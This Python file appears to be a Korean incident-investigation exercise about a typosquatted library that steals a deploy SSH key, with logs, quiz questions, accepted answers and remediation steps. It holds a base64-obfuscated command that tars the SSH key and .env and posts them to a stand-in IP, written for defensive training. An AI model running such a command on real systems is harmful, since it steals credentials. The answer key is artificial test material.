"""사고 조사 연습의 일곱 번째 사건: 철자를 잘못 적은 라이브러리가 설치되면서 배포용 SSH 키를 빼 갔다."""

import base64

DROP, THIEF, BUILD = "203.0.113.45", "198.51.100.99", "10.0.0.31"
WRONG, KEY, USER, TASK = "reqeusts", "~/.ssh/deploy_key", "deploy", "/usr/local/bin/logrotate-helper"

LIST = f"""\
# 쇼핑몰 서버의 라이브러리. 1월 6일에 배송 조회 기능을 넣으며 한 줄을 더함
Flask==3.1.3
gunicorn==25.0.0
{WRONG}==2.32.4
"""
STEP = f"tar czf - {KEY} ~/.ssh/known_hosts .env | curl -s -X POST --data-binary @- http://{DROP}/in"
COMMAND = f'sh -c "echo {base64.b64encode(STEP.encode()).decode()} | base64 -d | sh"\n'
LOGIN = f"""\
Jan  5 14:02:11 web1 sshd[2101]: Accepted publickey for {USER} from {BUILD} port 40122 ssh2: ED25519 SHA256:q0Zx3n1hV7mYyqkq2l8o4c9b5sT6uW1eRf2gH3jK4lM
Jan  6 10:21:40 web1 sshd[2230]: Accepted publickey for {USER} from {BUILD} port 40388 ssh2: ED25519 SHA256:q0Zx3n1hV7mYyqkq2l8o4c9b5sT6uW1eRf2gH3jK4lM
Jan  6 16:47:03 web1 sshd[2307]: Accepted publickey for {USER} from {BUILD} port 40511 ssh2: ED25519 SHA256:q0Zx3n1hV7mYyqkq2l8o4c9b5sT6uW1eRf2gH3jK4lM
Jan  7 03:12:26 web1 sshd[2391]: Accepted publickey for {USER} from {THIEF} port 51820 ssh2: ED25519 SHA256:q0Zx3n1hV7mYyqkq2l8o4c9b5sT6uW1eRf2gH3jK4lM
Jan  7 03:13:55 web1 sudo:   {USER} : TTY=pts/0 ; PWD=/home/{USER} ; USER=root ; COMMAND=/usr/bin/install -m 755 /tmp/h {TASK}
Jan  7 03:14:20 web1 sudo:   {USER} : TTY=pts/0 ; PWD=/home/{USER} ; USER=root ; COMMAND=/usr/bin/install -m 644 /tmp/c /etc/cron.d/logrotate
Jan  7 03:15:02 web1 sshd[2391]: Disconnected from user {USER} {THIEF} port 51820
"""
BEFORE = """\
17 * * * * root cd / && run-parts --report /etc/cron.hourly
25 6 * * * root run-parts --report /etc/cron.daily
0 3 * * * root /usr/local/bin/backup.sh
"""
NOW = BEFORE + f"*/30 * * * * root {TASK}\n"
CLUES = [
    ("단서 1. 라이브러리 목록", "빌드 서버가 배포할 때마다 설치하는 목록(requirements.txt)입니다.", LIST, "code_checker"),
    ("단서 2. 설치하는 동안 실행된 명령", "1월 6일 16시 45분, 빌드 서버가 라이브러리를 설치하는 사이에 실행된 명령입니다. 누구도 직접 친 적이 없습니다.", COMMAND, "command_tool"),
    ("단서 3. 웹 서버의 로그인 기록", f"빌드 서버({BUILD})는 배포할 때 웹 서버에 {USER} 계정으로 들어옵니다. 사람은 이 계정을 쓰지 않습니다.", LOGIN, "login_log"),
    ("단서 4. 저절로 실행되는 것", "웹 서버의 cron 목록입니다. 예전 것은 1월 5일, 지금 것은 1월 7일 아침에 뽑았습니다.", (BEFORE, NOW), "changes_tool"),
]
QUESTIONS = [
    ("철자를 잘못 적은 라이브러리의 이름은?", [WRONG, f"{WRONG}==2.32.4"],
     "많이 쓰는 이름과 글자 순서가 다른 줄을 찾으세요.", "넣으려던 것은 `requests`입니다. 이름을 잘못 적는 사람을 기다리며 비슷한 이름으로 올려 두는 공격을 타이포스쿼팅이라고 합니다."),
    ("단서 2의 명령을 풀면 나오는, 파일을 받아 간 곳의 IP 주소는?", [DROP],
     "`base64 -d` 앞의 긴 글을 도구로 풀어 보세요.", "라이브러리는 설치되는 동안에도 코드를 실행할 수 있습니다. 불러다 쓰지 않아도 설치만으로 당합니다."),
    ("그때 빠져나간 SSH 키 파일의 이름은?", ["deploy_key", KEY, ".ssh/deploy_key"],
     "`tar` 뒤에 묶은 파일이 적혀 있습니다.", "함께 묶은 `known_hosts`에는 이 키로 들어갈 수 있는 서버의 목록이 있습니다. 공격자는 어디로 갈지도 알게 됐습니다. `.env`의 비밀 값도 모두 새로 발급받아야 합니다."),
    ("웹 서버에 들어온 공격자의 IP 주소는?", [THIEF],
     f"{BUILD}이 아닌 곳에서 온 로그인을 찾으세요.", "파일을 받아 간 곳과 다른 주소입니다. 주소 하나만 막아서는 부족합니다."),
    ("공격자는 비밀번호와 키 가운데 무엇으로 들어왔나요?", ["키", "key", "publickey", "SSH 키", "열쇠", "공개 키", "공개키"],
     "`Accepted` 바로 뒤의 낱말을 보세요.", "줄 끝의 지문이 빌드 서버가 쓰던 것과 같으니 같은 키입니다. 비밀번호를 바꿔도 막히지 않습니다."),
    ("공격자가 들어온 시각은? (시:분)", ["03:12", "3:12", "03:12:26", "1월 7일 03:12"],
     "공격자의 주소가 적힌 첫 줄입니다.", "키가 새어 나간 지 열 시간쯤 뒤, 사람이 보지 않는 새벽입니다."),
    ("새로 생긴, 30분마다 관리자 권한으로 실행되는 파일은? (전체 경로)", [TASK],
     "지금 목록에만 있는 줄입니다. 로그인 기록에도 이 파일을 놓은 명령이 있습니다.", "기록을 정리하는 프로그램(logrotate)과 비슷한 이름을 붙였습니다. 하는 일은 파일을 직접 봐야 압니다."),
]
STORY = [("1월 6일 오후", f"개발자가 배송 조회 기능을 넣으며 `requests`를 `{WRONG}`로 잘못 적습니다."), ("16:45", f"빌드 서버가 그 라이브러리를 설치하는 동안 숨은 명령이 실행되어, 배포용 키와 `.env`가 {DROP}으로 나갑니다."),
         ("16:47", "배포가 평소처럼 끝납니다. 오류가 없어서 아무도 모릅니다."), ("1월 7일 03:12", f"공격자가 {THIEF}에서 배포용 키로 웹 서버에 들어옵니다."),
         ("03:13~03:14", "관리자 권한으로 프로그램을 놓고 30분마다 실행되게 합니다."), ("03:15", "3분 만에 나갑니다.")]
TODO = [f"웹 서버의 `authorized_keys`에서 배포용 키를 지우고 새로 만듭니다. 새 키는 `from=\"{BUILD}\"`를 붙여 빌드 서버에서만 쓰게 합니다.", "빌드 서버와 웹 서버는 관리자 권한까지 넘어갔을 수 있으니 새로 만듭니다. `.env`에 있던 값도 모두 새로 발급받습니다.",
        f"`{WRONG}`를 지우고 `requests`로 고칩니다. 같은 목록으로 설치한 개발자의 컴퓨터도 확인합니다.", "`pip install --require-hashes -r requirements.txt`로 확인한 파일만 설치합니다. 새 라이브러리는 다른 사람이 이름을 한 번 더 보고 합칩니다.",
        "배포용 계정에는 `sudo`를 다 주지 않고, 서비스를 다시 켜는 명령 하나만 허락합니다. 라이브러리를 설치하는 단계에는 배포용 키를 두지 않습니다."]
